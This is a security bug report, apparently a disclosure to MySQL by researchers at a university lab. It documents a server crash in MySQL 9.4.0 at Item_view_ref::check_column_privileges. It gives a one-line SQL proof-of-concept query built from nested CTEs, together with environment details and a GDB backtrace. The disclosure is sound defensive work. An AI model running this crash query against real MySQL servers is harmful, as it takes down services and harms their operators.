Hi, I found a potential security bug recently in the latest release version of MySQL server which crashes the server. The detail is as follow.

Description:

MySQL server 9.4.0 crashes at Item_view_ref::check_column_privileges

Server Version:
MySQL Server 9.4.0 (docker)
docker.io/library/mysql:9.4.0
sha256:90a3b642725710b3a8093cd1bdd678f7c618aa38ea33afd4d5e5fca21c0b88b0

Reported by:
Jingzhou Fu in WingTecher Lab of Tsinghua University
Zhiyong Wu in WingTecher Lab of Tsinghua University
Jie Liang in WingTecher Lab of Tsinghua University and Beihang University (email: liangjie.mailbox.cn@gmail.com)
Qifan Liu in WingTecher Lab of Tsinghua University and Beihang University (email: imchifan@buaa.edu.cn)

OS version and name:
Ubuntu 20.04.2 LTS (Focal Fossa)
Linux 5.4.195-1-pve #1 SMP PVE 5.4.195-1 (Wed, 13 Jul 2022 13:19:46 +0200) x86_64 x86_64 x86_64 GNU/Linux

PoC:
SELECT (WITH x AS (WITH x(x) AS (WITH x AS (SELECT 20000) SELECT 'g_id' FROM x ORDER BY 1) SELECT * FROM x WHERE x) (SELECT x FROM x WHERE 'f3'));

GDB Trace:
```
#0  0x0000000000e4f448 in Item_view_ref::check_column_privileges(unsigned char*) ()
#1  0x0000000000ac1398 in Item_ref::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#2  0x0000000000ac13d5 in Item_ref::walk(bool (Item::*)(unsigned char*), enum_walk, unsigned char*) ()
#3  0x0000000000adc301 in find_field_in_table_ref(THD*, Table_ref*, char const*, unsigned long, char const*, char const*, char const*, unsigned int, bool, Find_field_result*, Field**, Item_ident**) ()
#4  0x0000000000adc7d6 in find_field_in_tables(THD*, Item_ident*, Table_ref*, Table_ref*, int, unsigned int, Find_field_result*, Field**, Item_ident**) ()
#5  0x0000000000bd47d1 in find_order_in_list(THD*, Bounds_checked_array<Item*>, Table_ref*, ORDER*, mem_root_deque<Item*>*, bool, bool) ()
#6  0x0000000000bd4d5e in setup_order(THD*, Bounds_checked_array<Item*>, Table_ref*, mem_root_deque<Item*>*, ORDER*) ()
#7  0x0000000000beccf0 in Query_block::prepare(THD*, mem_root_deque<Item*>*) ()
#8  0x000000000101d929 in Query_block::prepare_query_term(THD*, Query_expression*, Change_current_query_block*, mem_root_deque<Item*>*, Query_result*, unsigned long long, unsigned long long, unsigned long long) ()
#9  0x0000000000c645d0 in Query_expression::prepare(THD*, Query_result*, mem_root_deque<Item*>*, unsigned long long, unsigned long long) ()
#10 0x0000000000f104db in Item_subselect::fix_fields(THD*, Item**) ()
#11 0x0000000000f10643 in Item_singlerow_subselect::fix_fields(THD*, Item**) ()
#12 0x0000000000acda3f in setup_fields(THD*, unsigned int, bool, bool, bool, mem_root_deque<Item*> const*, mem_root_deque<Item*>*, Bounds_checked_array<Item*>) ()
#13 0x0000000000bec976 in Query_block::prepare(THD*, mem_root_deque<Item*>*) ()
#14 0x0000000000bed8af in Sql_cmd_select::prepare_inner(THD*) ()
#15 0x0000000000bedee5 in Sql_cmd_dml::prepare(THD*) ()
#16 0x0000000000bf4689 in Sql_cmd_dml::execute(THD*) ()
#17 0x0000000000baf70a in mysql_execute_command(THD*, bool) ()
#18 0x0000000000bb32ef in dispatch_sql_command(THD*, Parser_state*, bool) ()
#19 0x0000000000bb541a in dispatch_command(THD*, COM_DATA const*, enum_server_command) ()
#20 0x0000000000bb61c9 in do_command(THD*) ()
#21 0x0000000000ced6ef in handle_connection ()
#22 0x0000000001df4532 in pfs_spawn_thread ()
#23 0x000071e5f57551aa in start_thread () from target:/lib64/libc.so.6
#24 0x000071e5f57d95b4 in clone () from target:/lib64/libc.so.6
```
